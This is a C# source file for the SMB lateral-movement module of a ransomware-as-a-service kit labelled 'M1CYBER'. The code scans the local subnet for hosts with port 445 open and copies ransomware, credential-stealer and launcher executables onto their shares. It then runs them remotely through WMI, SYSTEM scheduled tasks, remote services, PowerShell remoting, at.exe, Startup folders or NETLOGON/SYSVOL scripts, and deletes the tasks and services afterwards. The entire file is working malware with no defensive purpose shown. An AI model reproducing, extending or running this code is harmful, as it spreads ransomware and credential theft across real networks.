using System;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Diagnostics;
using System.Collections.Generic;
using System.Threading;
using System.Net.NetworkInformation;

namespace M1CYBER_RaaS
{
    class SMBPropagation
    {
        private const string LOG_FILE = @"C:\Windows\Temp\raas_smb_propagation.log";

        private static readonly string[] PAYLOADS = new string[] {
            "Launcher.exe", "Ransomware.exe", "CredentialStealer.exe",
            "Decryptor.exe", "SMBPropagation.exe"
        };

        static void Main(string[] args)
        {
            LogClear();
            Log("SMBPropagation v2 started");
            Log("Time: " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"));
            Log("");

            try
            {
                string payloadDir = GetPayloadDirectory();
                string myIp = GetLocalIP();
                Log("Local IP: " + myIp);
                Log("Payload dir: " + payloadDir);
                Log("");

                Log("Phase 1: Subnet discovery (ARP + net view)...");
                List<string> hosts = DiscoverHosts(myIp);
                Log("ARP/net view found " + hosts.Count + " hosts");

                Log("Phase 2: SMB scan (TCP port 445)...");
                List<string> smbTargets = new List<string>();
                foreach (string host in hosts)
                {
                    if (host == myIp) continue;
                    if (ScanPort(host, 445, 800))
                    {
                        smbTargets.Add(host);
                        Log("  SMB open: " + host);
                    }
                }

                if (smbTargets.Count == 0)
                {
                    Log("No SMB targets from cache, scanning full subnet...");
                    smbTargets = ScanSubnet(myIp);
                }

                Log("SMB targets: " + smbTargets.Count);

                Log("Phase 3: Lateral movement...");
                int success = 0;

                foreach (string target in smbTargets)
                {
                    Log("  Trying " + target + "...");

                    if (PropagateToTarget(target, payloadDir))
                    {
                        Log("  [OK] " + target + " infected");
                        success++;
                    }
                    else
                    {
                        Log("  [FAIL] " + target);
                    }
                }

                Log("");
                Log("Done: " + success + "/" + smbTargets.Count + " hosts");
            }
            catch (Exception ex)
            {
                Log("CRITICAL: " + ex.GetType().Name + " - " + ex.Message);
                Log("Stack: " + ex.StackTrace);
            }
        }

        static void Log(string msg)
        {
            Console.WriteLine(msg);
            try { File.AppendAllText(LOG_FILE, msg + Environment.NewLine); }
            catch { }
        }

        static void LogClear()
        {
            try { File.WriteAllText(LOG_FILE, ""); }
            catch { }
        }

        static string GetPayloadDirectory()
        {
            string exePath = System.Reflection.Assembly.GetExecutingAssembly().Location;
            string dir = Path.GetDirectoryName(exePath);
            if (Directory.Exists(dir))
                return dir;

            string[] searchPaths = new string[] {
                @"C:\M1CYBER",
                @"C:\Windows\Temp\_M1CYBER_staging",
                @"C:\Windows\Temp",
            };

            foreach (string path in searchPaths)
            {
                if (!Directory.Exists(path)) continue;
                foreach (string payload in PAYLOADS)
                {
                    if (File.Exists(Path.Combine(path, payload)))
                        return path;
                }
            }

            return dir ?? @"C:\M1CYBER";
        }

        static string GetLocalIP()
        {
            try
            {
                NetworkInterface[] interfaces = NetworkInterface.GetAllNetworkInterfaces();
                foreach (NetworkInterface ni in interfaces)
                {
                    if (ni.OperationalStatus != OperationalStatus.Up)
                        continue;

                    IPInterfaceProperties props = ni.GetIPProperties();
                    foreach (UnicastIPAddressInformation ip in props.UnicastAddresses)
                    {
                        if (ip.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            string addr = ip.Address.ToString();
                            if (addr.StartsWith("192.168.") || addr.StartsWith("10.") || addr.StartsWith("172.16."))
                                return addr;
                        }
                    }
                }
            }
            catch { }

            try
            {
                string output = RunCmd("ipconfig");
                string[] lines = output.Split(new char[] { '\n' });
                foreach (string line in lines)
                {
                    if ((line.Contains("192.168.") || line.Contains("10.") || line.Contains("172.16."))
                        && (line.Contains("IPv4") || line.Contains("Address")))
                    {
                        int idx = line.IndexOf(':');
                        if (idx >= 0 && idx < line.Length - 1)
                            return line.Substring(idx + 1).Trim();
                    }
                }
            }
            catch { }

            return "127.0.0.1";
        }

        static List<string> DiscoverHosts(string localIp)
        {
            List<string> hosts = new List<string>();
            string[] segs = localIp.Split(new char[] { '.' });
            if (segs.Length != 4) return hosts;
            string subnet = segs[0] + "." + segs[1] + "." + segs[2] + ".";

            try
            {
                string arp = RunCmd("arp -a");
                string[] lines = arp.Split(new char[] { '\n' });
                foreach (string line in lines)
                {
                    string[] parts = line.Split(new char[] { ' ' });
                    foreach (string part in parts)
                    {
                        string t = part.Trim();
                        if (t.StartsWith(subnet) && t != subnet + "255")
                        {
                            if (!hosts.Contains(t))
                            {
                                hosts.Add(t);
                                Log("  [ARP] " + t);
                            }
                        }
                    }
                }
            }
            catch { }

            try
            {
                string netView = RunCmd("net view");
                string[] lines = netView.Split(new char[] { '\n' });
                foreach (string line in lines)
                {
                    string t = line.Trim();
                    if (t.StartsWith("\\\\"))
                    {
                        string hostname = t.Substring(2).Trim();
                        try
                        {
                            IPHostEntry entry = Dns.GetHostEntry(hostname);
                            foreach (IPAddress addr in entry.AddressList)
                            {
                                string ip = addr.ToString();
                                if (!hosts.Contains(ip))
                                {
                                    hosts.Add(ip);
                                    Log("  [NetView] " + hostname + " -> " + ip);
                                }
                            }
                        }
                        catch { }
                    }
                }
            }
            catch { }

            return hosts;
        }

        static List<string> ScanSubnet(string localIp)
        {
            List<string> results = new List<string>();
            string[] segs = localIp.Split(new char[] { '.' });
            if (segs.Length != 4) return results;
            string subnet = segs[0] + "." + segs[1] + "." + segs[2] + ".";

            Log("  Scanning " + subnet + "1-254...");
            int found = 0;

            for (int i = 1; i <= 254; i++)
            {
                string ip = subnet + i;
                if (ip == localIp) continue;

                if (ScanPort(ip, 445, 400))
                {
                    results.Add(ip);
                    Log("  [Scan] SMB: " + ip);
                    found++;

                    if (found >= 10) break;
                }
            }

            return results;
        }

        static bool ScanPort(string host, int port, int timeoutMs)
        {
            try
            {
                TcpClient client = new TcpClient();
                IAsyncResult result = client.BeginConnect(host, port, null, null);
                bool ok = result.AsyncWaitHandle.WaitOne(timeoutMs, false);
                if (ok) client.EndConnect(result);
                client.Close();
                return ok;
            }
            catch
            {
                return false;
            }
        }

        static bool PropagateToTarget(string targetIp, string payloadDir)
        {
            RunCmdWithTimeout("net use \\\\" + targetIp + "\\IPC$ /delete /y", 3);
            RunCmdWithTimeout("net use \\\\" + targetIp + "\\C$ /delete /y", 3);
            RunCmdWithTimeout("net use \\\\" + targetIp + "\\ADMIN$ /delete /y", 3);

            Log("    [1/6] WMI (fastest for admin)...");
            if (TryWMIExec(targetIp, payloadDir)) return true;

            Log("    [2/6] SchTasks SYSTEM...");
            if (TrySchTasksExec(targetIp, payloadDir)) return true;

            Log("    [3/6] Mounting C$...");
            if (TryMountAndCopy(targetIp, "C$", payloadDir)) return true;

            Log("    [4/6] Enumerating writable shares...");
            if (TryWritableShare(targetIp, payloadDir)) return true;

            Log("    [5/6] Remote service creation...");
            if (TryRemoteService(targetIp, payloadDir)) return true;

            Log("    [6/6] NETLOGON/SYSVOL...");
            if (TryLogonScriptInject(targetIp, payloadDir)) return true;

            return false;
        }

        static bool TryWMIExec(string targetIp, string payloadDir)
        {
            string remoteDir = "\\\\" + targetIp + "\\C$\\Windows\\Temp\\_M1CYBER_staging";
            Log("      Copying payloads via C$...");
            try
            {
                if (!Directory.Exists(remoteDir))
                    Directory.CreateDirectory(remoteDir);
            }
            catch
            {
                Log("      C$ not accessible");
                return false;
            }

            int copied = 0;
            foreach (string payload in PAYLOADS)
            {
                try
                {
                    File.Copy(Path.Combine(payloadDir, payload), remoteDir + "\\" + payload, true);
                    copied++;
                }
                catch { }
            }
            Log("      Copied " + copied + " payloads");

            if (copied == 0) return false;

            string launcher = @"C:\Windows\Temp\_M1CYBER_staging\Launcher.exe";
            string wmiResult = RunCmdWithTimeout("wmic /node:" + targetIp + " process call create \"cmd.exe /c " + launcher + " > C:\\Windows\\Temp\\raas_exec.log 2>&1\"", 15);
            Log("      WMI: " + Truncate(wmiResult, 100));

            if (wmiResult.Contains("0;") || wmiResult.Contains("ProcessId") || wmiResult.Contains("ReturnValue = 0"))
            {
                Log("      [+] WMI execution successful");
                return true;
            }

            return false;
        }

        static bool TrySchTasksExec(string targetIp, string payloadDir)
        {
            try
            {
                string remoteDir = "\\\\" + targetIp + "\\C$\\Windows\\Temp\\_M1CYBER_staging";
                try { Directory.CreateDirectory(remoteDir); }
                catch { return false; }

                foreach (string payload in PAYLOADS)
                {
                    try { File.Copy(Path.Combine(payloadDir, payload), remoteDir + "\\" + payload, true); }
                    catch { }
                }

                string launcher = @"C:\Windows\Temp\_M1CYBER_staging\Launcher.exe";
                string create = "schtasks /create /tn \"M1CYBERSvc\" /tr \"cmd.exe /c " + launcher + " > C:\\Windows\\Temp\\raas_exec.log 2>&1\" /sc once /st 00:00 /ru SYSTEM /s " + targetIp + " /f 2>&1";
                string result = RunCmdWithTimeout(create, 15);
                Log("      Create: " + Truncate(result, 100));

                if (result.Contains("réussie") || result.Contains("success"))
                {
                    Log("      Task created, running...");
                    RunCmdWithTimeout("schtasks /run /tn \"M1CYBERSvc\" /s " + targetIp, 10);
                    Thread.Sleep(3000);
                    RunCmdWithTimeout("schtasks /delete /tn \"M1CYBERSvc\" /s " + targetIp + " /f", 5);
                    Log("      [+] SchTasks execution triggered");
                    return true;
                }
            }
            catch { }
            return false;
        }

        static bool TryWritableShare(string targetIp, string payloadDir)
        {
            try
            {
                string netViewResult = RunCmdWithTimeout("net view \\\\" + targetIp, 10);
                List<string> shares = new List<string>();

                string[] lines = netViewResult.Split(new char[] { '\n' });
                foreach (string line in lines)
                {
                    string trimmed = line.Trim();
                    if (trimmed.Contains("Disque") || trimmed.Contains("Disk"))
                    {
                        string first = ExtractFirstWord(trimmed);
                        if (!string.IsNullOrEmpty(first) && first != "Share" && first != "---")
                        {
                            shares.Add(first);
                        }
                    }
                }

                shares.Add("Users");
                shares.Add("Shared");
                shares.Add("Public");
                shares.Add("Data");
                shares.Add("Transfert");
                shares.Add("Exchange");

                Log("      Found " + shares.Count + " shares to test");

                foreach (string share in shares)
                {
                    if (share == "C$" || share == "ADMIN$" || share == "IPC$") continue;

                    string netUseCmd = "net use \\\\" + targetIp + "\\" + share + " 2>&1";
                    string result = RunCmdWithTimeout(netUseCmd, 8);

                    bool ok = result.Contains("réussi") || result.Contains("success")
                           || result.Contains("déjà connecté") || result.Contains("terminée correctement");

                    if (!ok)
                    {
                        Log("      " + share + ": auth failed");
                        RunCmdWithTimeout("net use \\\\" + targetIp + "\\" + share + " /delete /y", 2);
                        continue;
                    }

                    string testFile = "\\\\" + targetIp + "\\" + share + "\\_m1cyber_test.dat";
                    try
                    {
                        File.WriteAllText(testFile, "M1CYBER lateral movement test");
                        File.Delete(testFile);
                        Log("      " + share + ": WRITABLE!");

                        string remoteDir = "\\\\" + targetIp + "\\" + share + "\\_M1CYBER_payloads";
                        try { Directory.CreateDirectory(remoteDir); }
                        catch { remoteDir = "\\\\" + targetIp + "\\" + share; }

                        int copied = 0;
                        foreach (string payload in PAYLOADS)
                        {
                            string localPath = Path.Combine(payloadDir, payload);
                            if (!File.Exists(localPath)) continue;
                            try
                            {
                                File.Copy(localPath, remoteDir + "\\" + payload, true);
                                copied++;
                                Log("        Copied: " + payload);
                            }
                            catch { }
                        }

                        RunCmdWithTimeout("net use \\\\" + targetIp + "\\" + share + " /delete /y", 2);

                        if (copied >= 2)
                        {
                            Log("      [+] Payloads deployed to writable share: " + share);

                            string launcher = remoteDir + "\\Launcher.exe";
                            TryRemoteExec(targetIp, launcher);
                            return true;
                        }
                    }
                    catch
                    {
                        Log("      " + share + ": read-only");
                    }

                    RunCmdWithTimeout("net use \\\\" + targetIp + "\\" + share + " /delete /y", 2);
                }
            }
            catch (Exception ex)
            {
                Log("      Share scan error: " + ex.Message);
            }
            return false;
        }

        static bool TryLogonScriptInject(string targetIp, string payloadDir)
        {
            try
            {
                string[] logonPaths = {
                    "\\\\" + targetIp + "\\NETLOGON",
                    "\\\\" + targetIp + "\\SYSVOL",
                };

                foreach (string path in logonPaths)
                {
                    try
                    {
                        Directory.GetFiles(path);
                        Log("      " + path + ": readable, testing write...");

                        string testFile = path + "\\_m1cyber_test.bat";
                        try
                        {
                            File.WriteAllText(testFile, "@echo M1CYBER test");
                            File.Delete(testFile);
                            Log("      " + path + ": WRITABLE!");

                            foreach (string payload in PAYLOADS)
                            {
                                string localPath = Path.Combine(payloadDir, payload);
                                if (File.Exists(localPath))
                                {
                                    try { File.Copy(localPath, path + "\\" + payload, true); }
                                    catch { }
                                }
                            }

                            Log("      [+] Payloads deployed to " + path + " (will execute on user logon)");
                            return true;
                        }
                        catch
                        {
                            Log("      " + path + ": not writable");
                        }
                    }
                    catch
                    {
                        Log("      " + path + ": not accessible");
                    }
                }
            }
            catch { }
            return false;
        }

        static bool TryRemoteService(string targetIp, string payloadDir)
        {
            try
            {
                string remoteExe = @"C:\Windows\Temp\_M1CYBER_staging\Launcher.exe";

                try
                {
                    string remoteDir = "\\\\" + targetIp + "\\C$\\Windows\\Temp\\_M1CYBER_staging";
                    if (Directory.Exists(remoteDir))
                    {
                        Log("      Remote staging dir already exists, trying service...");
                    }
                }
                catch { }

                string scCmds = "sc \\\\" + targetIp + " query 2>&1";
                string scQuery = RunCmdWithTimeout(scCmds, 10);
                bool scAccessible = scQuery.Contains("SERVICE_NAME") || scQuery.Contains("spécifié")
                                || scQuery.Contains("DISPLAY_NAME");

                if (!scAccessible)
                {
                    Log("      SCM not accessible from current user");
                    return false;
                }

                Log("      SCM accessible, trying service creation...");

                string svcName = "M1Cyber" + DateTime.Now.Second;
                string createCmd = "sc \\\\" + targetIp + " create " + svcName + " binPath= \"cmd.exe /c " + remoteExe + "\" start= demand 2>&1";
                string createResult = RunCmdWithTimeout(createCmd, 10);
                Log("      sc create: " + Truncate(createResult, 100));

                if (createResult.Contains("1072") || createResult.Contains("FAILED") || createResult.Contains("échec")
                    || createResult.Contains("refusé") || createResult.Contains("denied"))
                {
                    Log("      Service creation denied - insufficient privileges");
                    RunCmdWithTimeout("sc \\\\" + targetIp + " delete " + svcName, 3);
                    return false;
                }

                if (createResult.Contains("CREATE_SERVICE") || createResult.Contains("success") || createResult.Contains("réussite"))
                {
                    Log("      [+] Service created! Starting...");
                    RunCmdWithTimeout("sc \\\\" + targetIp + " start " + svcName, 10);
                    Thread.Sleep(5000);
                    RunCmdWithTimeout("sc \\\\" + targetIp + " delete " + svcName, 3);
                    return true;
                }

                RunCmdWithTimeout("sc \\\\" + targetIp + " delete " + svcName, 3);
            }
            catch (Exception ex)
            {
                Log("      Service error: " + ex.Message);
            }
            return false;
        }

        static void TryRemoteExec(string targetIp, string launcherPath)
        {
            Log("      Attempting remote execution as standard user...");

            if (TrySchTasksNoPassword(targetIp, launcherPath)) return;
            if (TryPowerShellRemoting(targetIp, launcherPath)) return;
            if (TrySchTasksAsUser(targetIp, launcherPath)) return;
            if (TryStartupFolder(targetIp, launcherPath)) return;
            if (TryAtCommand(targetIp, launcherPath)) return;
            if (TryWMIWithCredentials(targetIp, launcherPath)) return;

            Log("      [!] All execution methods failed - payloads deposited but not executed");
            Log("      [!] Manual execution required: open share and run Launcher.exe");
        }

        static bool TrySchTasksNoPassword(string targetIp, string launcherPath)
        {
            try
            {
                string[] serviceAccounts = {
                    "NT AUTHORITY\\NETWORK SERVICE",
                    "NT AUTHORITY\\LOCAL SERVICE",
                    "SYSTEM",
                };

                foreach (string account in serviceAccounts)
                {
                    string create = "schtasks /create /tn \"M1CY" + (account.Contains("NETWORK") ? "NS" : account.Contains("LOCAL") ? "LS" : "SY")
                        + "\" /tr \"cmd.exe /c " + launcherPath + " > C:\\Windows\\Temp\\raas_exec.log 2>&1\""
                        + " /sc once /st 00:00 /ru \"" + account + "\" /s " + targetIp + " /f 2>&1";
                    string result = RunCmdWithTimeout(create, 10);

                    if (result.Contains("réussie") || result.Contains("success") || result.Contains("créée"))
                    {
                        Log("      [+] SchTasks " + account + " created, running...");
                        string runResult = RunCmdWithTimeout("schtasks /run /tn \"M1CY" + (account.Contains("NETWORK") ? "NS" : account.Contains("LOCAL") ? "LS" : "SY") + "\" /s " + targetIp, 10);
                        Log("      SchTasks run: " + Truncate(runResult, 80));
                        Thread.Sleep(3000);
                        RunCmdWithTimeout("schtasks /delete /tn \"M1CY" + (account.Contains("NETWORK") ? "NS" : account.Contains("LOCAL") ? "LS" : "SY") + "\" /s " + targetIp + " /f", 5);
                        return true;
                    }

                    if (result.Contains("réussie") || result.Contains("OK") || (result.Contains("créée") && !result.Contains("ERROR")))
                        return true;

                    Log("      SchTasks " + account + ": " + Truncate(result, 80));
                }
            }
            catch (Exception ex)
            {
                Log("      SchTasks error: " + ex.Message);
            }
            return false;
        }

        static bool TryWMIWithCredentials(string targetIp, string launcherPath)
        {
            try
            {
                string wmiPSCmd = "powershell -command \"$cred = [System.Management.Automation.PSCredential]::Empty; "
                    + "Invoke-WmiMethod -Class Win32_Process -Name Create "
                    + "-ArgumentList 'cmd.exe /c " + launcherPath + " > C:\\Windows\\Temp\\raas_exec.log 2>&1' "
                    + "-ComputerName " + targetIp + " -Credential $cred\" 2>&1";
                string result = RunCmdWithTimeout(wmiPSCmd, 15);
                Log("      WMI empty cred: " + Truncate(result, 100));

                if (!result.Contains("Access is denied") && !result.Contains("Accès refusé")
                    && (result.Contains("__PARAMETERS") || result.Contains("ReturnValue")))
                {
                    Log("      [+] WMI execution succeeded");
                    return true;
                }
            }
            catch { }
            return false;
        }

        static bool TryPowerShellRemoting(string targetIp, string launcherPath)
        {
            try
            {
                string psCmd = "powershell -command \"Invoke-Command -ComputerName " + targetIp
                    + " -ScriptBlock { Start-Process -FilePath '" + launcherPath + "' -NoNewWindow }\" 2>&1";
                string result = RunCmdWithTimeout(psCmd, 15);
                Log("      PSRemoting: " + Truncate(result, 120));

                if (!result.Contains("Access is denied") && !result.Contains("Accès refusé")
                    && !result.Contains("WinRM") && !result.Contains("échec"))
                {
                    Log("      [+] PowerShell remoting execution attempted");
                    return true;
                }

                string psCmd2 = "powershell -command \"Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c "
                    + launcherPath + "' -ComputerName " + targetIp + "\" 2>&1";
                string result2 = RunCmdWithTimeout(psCmd2, 15);
                Log("      PS WMI: " + Truncate(result2, 120));

                if (!result2.Contains("Access is denied") && !result2.Contains("Accès refusé")
                    && (result2.Contains("__PARAMETERS") || result2.Contains("ReturnValue")))
                {
                    Log("      [+] PowerShell WMI method executed");
                    return true;
                }
            }
            catch { }
            return false;
        }

        static bool TrySchTasksAsUser(string targetIp, string launcherPath)
        {
            try
            {
                string user = Environment.UserDomainName + "\\" + Environment.UserName;
                Log("      SchTasks as " + user + "...");

                string create = "schtasks /create /tn \"M1CYUserTask\" /tr \"cmd.exe /c " + launcherPath
                    + " > C:\\Windows\\Temp\\raas_exec.log 2>&1\" /sc once /st 00:00 /ru \"" + user
                    + "\" /s " + targetIp + " /f 2>&1";
                string result = RunCmdWithTimeout(create, 10);

                if (!result.Contains("ERROR") && !result.Contains("erreur") && !result.Contains("refusé"))
                {
                    Log("      SchTasks user: created, running...");
                    RunCmdWithTimeout("schtasks /run /tn \"M1CYUserTask\" /s " + targetIp, 10);
                    Thread.Sleep(3000);
                    RunCmdWithTimeout("schtasks /delete /tn \"M1CYUserTask\" /s " + targetIp + " /f", 5);
                    return true;
                }

                Log("      SchTasks user: " + Truncate(result, 80));
            }
            catch { }
            return false;
        }

        static bool TryStartupFolder(string targetIp, string launcherPath)
        {
            try
            {
                string startupPath = "\\\\" + targetIp + "\\C$\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp";

                try
                {
                    string[] existing = Directory.GetFiles(startupPath);
                    Log("      Startup folder accessible (" + existing.Length + " entries), depositing...");
                }
                catch
                {
                    return false;
                }

                string sourceLauncher = launcherPath.Replace("/", "\\");
                try
                {
                    File.Copy(sourceLauncher, startupPath + "\\Launcher.exe", true);
                    Log("      [+] Payload deposited in Startup folder (executes at next user logon)");
                    return true;
                }
                catch
                {
                    Log("      Startup folder: write denied");
                }
            }
            catch { }
            return false;
        }

        static bool TryAtCommand(string targetIp, string launcherPath)
        {
            try
            {
                string atCmd = "at \\\\" + targetIp + " 00:00 cmd.exe /c " + launcherPath + " 2>&1";
                string result = RunCmdWithTimeout(atCmd, 8);
                Log("      at.exe: " + Truncate(result, 100));

                if (!result.Contains("refusé") && !result.Contains("denied") && !result.Contains("ERROR")
                    && !result.Contains("introuvable"))
                {
                    Log("      [+] 'at' command executed on remote target");
                    return true;
                }
            }
            catch { }
            return false;
        }

        static string ExtractFirstWord(string input)
        {
            if (string.IsNullOrEmpty(input)) return "";
            string[] parts = input.Split(new char[] { ' ' });
            foreach (string p in parts)
                if (!string.IsNullOrEmpty(p)) return p;
            return "";
        }

        static bool TryMountAndCopy(string targetIp, string share, string payloadDir)
        {
            string netUseCmd = "net use \\\\" + targetIp + "\\" + share + " 2>&1";
            string netResult = RunCmdWithTimeout(netUseCmd, 10);
            Log("      net use " + share + ": " + Truncate(netResult, 80));

            bool connected = netResult.Contains("réussi") || netResult.Contains("success")
                          || netResult.Contains("déjà connecté") || netResult.Contains("already connected")
                          || netResult.Contains("terminée correctement");

            if (!connected)
            {
                Log("      C$ connection failed, trying with explicit empty creds...");
                netUseCmd = "net use \\\\" + targetIp + "\\" + share + " \"\" /USER:\"\" 2>&1";
                netResult = RunCmdWithTimeout(netUseCmd, 10);
                Log("      net use " + share + " (null): " + Truncate(netResult, 80));
                connected = netResult.Contains("réussi") || netResult.Contains("success");
            }

            if (!connected)
            {
                Log("      Cannot access " + share + " - user may lack admin rights on target");
                return false;
            }

            string remoteDir = "\\\\" + targetIp + "\\" + share + "\\Windows\\Temp\\_M1CYBER_staging";
            try
            {
                if (!Directory.Exists(remoteDir))
                    Directory.CreateDirectory(remoteDir);
            }
            catch (Exception ex)
            {
                Log("      CreateDir failed: " + ex.Message);
                RunCmdWithTimeout("net use \\\\" + targetIp + "\\" + share + " /delete /y", 3);
                return false;
            }

            int copied = 0;
            foreach (string payload in PAYLOADS)
            {
                string localPath = Path.Combine(payloadDir, payload);
                if (!File.Exists(localPath))
                {
                    Log("      Missing: " + payload);
                    continue;
                }
                try
                {
                    File.Copy(localPath, remoteDir + "\\" + payload, true);
                    copied++;
                    Log("      Copied: " + payload);
                }
                catch (Exception ex)
                {
                    Log("      Copy fail: " + payload + " - " + ex.Message);
                }
            }

            Log("      Copied " + copied + "/" + PAYLOADS.Length);

            if (copied > 0)
            {
                string launcher = @"C:\Windows\Temp\_M1CYBER_staging\Launcher.exe";

                string wmiExec = "wmic /node:" + targetIp + " process call create \"cmd.exe /c " + launcher + " > C:\\Windows\\Temp\\raas_exec.log 2>&1\"";
                string wmiResult = RunCmdWithTimeout(wmiExec, 15);
                Log("      WMI: " + Truncate(wmiResult, 100));

                string schCreate = "schtasks /create /tn \"M1CYBERTask\" /tr \"" + launcher + "\" /sc once /st 00:00 /ru SYSTEM /s " + targetIp + " /f 2>&1";
                string schResult = RunCmdWithTimeout(schCreate, 10);
                Log("      SchTasks: " + Truncate(schResult, 100));
                if (!schResult.Contains("ERROR"))
                {
                    RunCmdWithTimeout("schtasks /run /tn \"M1CYBERTask\" /s " + targetIp, 10);
                    RunCmdWithTimeout("schtasks /delete /tn \"M1CYBERTask\" /s " + targetIp + " /f", 5);
                }
            }

            RunCmdWithTimeout("net use \\\\" + targetIp + "\\" + share + " /delete /y", 3);
            return copied > 0;
        }

        static string Truncate(string s, int maxLen)
        {
            if (string.IsNullOrEmpty(s)) return s;
            if (s.Length <= maxLen) return s;
            return s.Substring(0, maxLen);
        }

        static string RunCmd(string command)
        {
            return RunCmdWithTimeout(command, 15);
        }

        static string RunCmdWithTimeout(string command, int timeoutSec)
        {
            try
            {
                Process p = new Process();
                p.StartInfo.FileName = "cmd.exe";
                p.StartInfo.Arguments = "/c " + command;
                p.StartInfo.RedirectStandardOutput = true;
                p.StartInfo.RedirectStandardError = true;
                p.StartInfo.UseShellExecute = false;
                p.StartInfo.CreateNoWindow = true;
                p.Start();

                string output = "";
                string error = "";

                if (!p.HasExited)
                {
                    p.WaitForExit(timeoutSec * 1000);
                }

                if (!p.HasExited)
                {
                    p.Kill();
                    return "[TIMEOUT after " + timeoutSec + "s]";
                }

                output = p.StandardOutput.ReadToEnd();
                error = p.StandardError.ReadToEnd();

                string combined = (output + error).Trim();
                if (combined.Length == 0) return "[empty output]";
                return combined;
            }
            catch (Exception ex)
            {
                return "[ERROR: " + ex.Message + "]";
            }
        }
    }
}
